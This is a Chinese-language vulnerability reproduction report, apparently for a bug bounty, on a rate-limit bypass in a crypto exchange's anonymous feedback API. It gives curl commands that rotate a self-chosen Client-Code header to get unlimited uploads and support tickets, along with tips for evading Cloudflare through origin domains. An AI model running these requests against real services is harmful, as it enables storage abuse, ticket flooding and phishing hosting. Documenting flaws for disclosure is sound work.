# Bitbase /exapi 匿名反馈链：限额按可控 Client-Code 计数 → 无限上传 + 无限建单

## 1. 前置条件

- `/exapi/user/public/feedback/*` 可达（交易所移动网关，public 命名空间）。零账号、零 Cookie、零 Authorization/token。
- 任意自造 `Client-Code` 请求头即可（UUID 形式最省事，无签名、无时间戳、无服务端绑定校验）。
- 执行机有系统/记录代理时必须 `curl --noproxy '*'`（multipart 会被中间层改写，出假 200/假空 body）。
- 直连主域若返回 `403 cf-mitigated:challenge`（Cloudflare managed challenge），改用同后端的镜像线 / 源站落地域：同一后端，接口与限额行为一致。

## 2. 平台自报的控制项（关键对照）

```bash
H=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS --noproxy '*' -A "$UA" "$H/exapi/user/public/feedback/config"
```

```json
{"code":200,"data":{"dailySubmitLimit":10,"attachmentMaxCount":5,"imageMaxSizeMb":2}}
```

这行 `dailySubmitLimit=10` 是后面判定的锚点：**产品明确声明了每日 10 次限额**，绕过它才算缺陷，而不是"没限额"。

## 3. 步骤 1：固定 Client-Code 打到限额（证明计数键）

```bash
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8AAAwB/gAL/9kHqAAAAAElFTkSuQmCC' | base64 -d > probe.png

CC=99999999-8888-7777-6666-555555555555
for i in $(seq 1 11); do
  echo "== $i"
  curl -sS --noproxy '*' -A "$UA" -H "Client-Code: $CC" \
       -F 'file=@probe.png;type=image/png' \
       "$H/exapi/user/public/feedback/upload"; echo
done
```

期望：

- 第 1–10 次：`{"code":200,"msg":"Success.","data":["https://static.<target>/1/user/feedback/<uuid>-<ts>.png"]}`
- 第 11 次：`{"code":500,"msg":"UC_SERVICE_USER_IMPL_138"}`

第 11 次的错误码是**限额拒绝**，不是文件类型错误（类型错误是 `UC_SERVICE_USER_FILE_TYPE_ERROR`）。这一步同时排除了 IP 限速：同一个源 IP 在前 10 次全部成功。

## 4. 步骤 2：换任意 UUID 立即恢复配额（绕过）

```bash
curl -sS --noproxy '*' -A "$UA" \
  -H 'Client-Code: aaaaaaaa-1111-2222-3333-444444444444' \
  -F 'file=@probe.png;type=image/png' \
  "$H/exapi/user/public/feedback/upload"
```

期望：`{"code":200,"msg":"Success.","data":["https://static.<target>/1/user/feedback/<新key>.png"]}`

结论：限额的计数键就是请求头 `Client-Code`，而它是攻击者完全可控的。循环"每 10 次换一个 UUID"= 无限上传，对象直接落生产 S3 并由 `static.<target>` CDN 公网托管（存储滥用 / 钓鱼素材外链 / 品牌域背书）。

## 5. 步骤 3：同一可控标识无限建真实客服工单

```bash
curl -sS --noproxy '*' -A "$UA" \
  -H 'Client-Code: cccccccc-1111-2222-3333-444444444444' \
  -H 'Content-Type: application/json' \
  -d '{"businessScenarioCode":"GENERAL","problemCategoryCode":"GENERAL","title":"quota-probe","detail":"quota-probe"}' \
  "$H/exapi/user/public/feedback/submit"
```

期望：

```json
{"code":200,"data":{"feedbackId":2360000561,"ticketNo":"FB-20261119-0047","submitTime":"2026-11-18 22:46:48"}}
```

换一个 Client-Code 再发 → `ticketNo` 递增（如 `FB-20261119-0048`）。`title` / `detail` 全部由验证者控制，落的是客服真实队列，可灌单、可投递钓鱼素材。

## 6. 判定成立的三条缺一不可

1. **同 code 第 11 次被 `UC_SERVICE_USER_IMPL_138` 拒，换 code 立刻 200** —— 证明计数键是 header 而不是 IP/会话；
2. **`feedback/config` 自报 `dailySubmitLimit=10`** —— 证明这是平台声明要做的控制，绕过它是配置/逻辑缺陷，不是设计如此；
3. **`submit` 回 `feedbackId` + 递增 `ticketNo`** —— 证明落的是真实工单队列，不只是一个无副作用的 200。

## 7. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `403 cf-mitigated:challenge` | 撞 Cloudflare 主域，换同后端镜像线或源站落地域 |
| `401 Token expire.` | 打到了 `/acapi` 前缀（那是正常鉴权入口），换 `/exapi` 或 `/uaapi` |
| `500 UC_SERVICE_USER_FILE_TYPE_ERROR` | 魔数/扩展名不在图片白名单（要真 PNG/JPG/GIF，≤2MB） |
| 一直触发限额 | 复用了同一个 `Client-Code`；若换 code 仍被限，说明计数键已改成 IP+code 组合，该结论需重测 |
| 假 200 / 空 body | 走了本机代理，加 `--noproxy '*'` / `trust_env=False` |

## 8. 影响边界（如实）

- 已确认：限额可被无限绕过 → 生产 S3 无限写入 + CDN 公网托管；匿名无限创建真实客服工单（队列灌单、钓鱼素材投递）。
- 上传侧仍受图片魔数/扩展名白名单约束（不能当任意文件写入/webshell 用），利用上限是"官方域下的免费图床 + 存储/队列滥用"。
- 与同命名空间的 `/user/public/feedback/my` 零鉴权读、`/user/public/feedback/upload` 零鉴权写是同一组网关配置缺陷；遇到同类交易所移动网关（`/exapi`、`/uaapi`、`/mapi` 等 public 前缀）应把 `feedback` 全组接口（config / upload / submit / my）都过一遍 401/200 对照。

## 9. 操作边界

只上传 1x1 探针、只建 1–2 单作证。不要批量刷存储或往真实客服队列灌单。